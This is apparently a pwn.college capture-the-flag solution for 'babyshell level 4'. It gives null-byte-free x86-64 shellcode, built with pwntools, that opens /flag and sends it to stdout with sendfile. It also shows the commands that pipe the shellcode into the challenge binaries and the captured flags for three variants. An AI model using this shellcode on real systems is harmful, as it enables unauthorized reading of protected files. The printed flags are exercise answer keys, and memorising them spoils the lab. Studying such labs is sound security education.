## Solution

<details>
  <summary>teaching1</summary>

```python
from pwn import *

sys.stdout.buffer.write(asm("""
    movabs  rbx, 0x11111167616c662f
    shl     rbx, 0x18
    shr     rbx, 0x18
    push    rbx
    
    mov     rdx, 0x1111111111111104
    shl     rdx, 0x38
    shr     rdx, 0x30
    xor     rsi, rsi
    mov     rdi, rsp
    mov     rax, 0x1111111111111102
    shl     rax, 0x38
    shr     rax, 0x38
    syscall
    
    mov     r10, 0x11111111111103e8
    shl     r10, 0x30
    shr     r10, 0x30
    xor     rdx, rdx
    mov     rsi, rax
    mov     rdi, 0x1111111111111101
    shl     rdi, 0x38
    shr     rdi, 0x38
    mov     rax, 0x1111111111111128
    shl     rax, 0x38
    shr     rax, 0x38
    syscall
    
    xor     rdi, rdi
    mov     rax, 0x111111111111113c
    shl     rax, 0x38
    shr     rax, 0x38
    syscall
""", arch="amd64", os="linux"))
```
```bash
python3 babyshell.py | /babyshell_level4_teaching1
# pwn_college{e916f9a41a97a07bab0a9db0b8905ff700415fc4}
```
</details>

<details>
  <summary>testing1</summary>

```python
python3 babyshell.py | /babyshell_level4_testing1
# pwn_college{68e559b2d5d94c1747bbc741066b0e983ade413d}
```
</details>

<details>
  <summary>testing2</summary>

```python
python3 babyshell.py | /babyshell_level4_testing2
# pwn_college{e3fbf99bcb53408325904819b0cf9dbca63bca75}
```
</details>

## Reference
* https://null-byte.wonderhowto.com/how-to/writing-64-bit-shellcode-part-2-removing-null-bytes-0161591/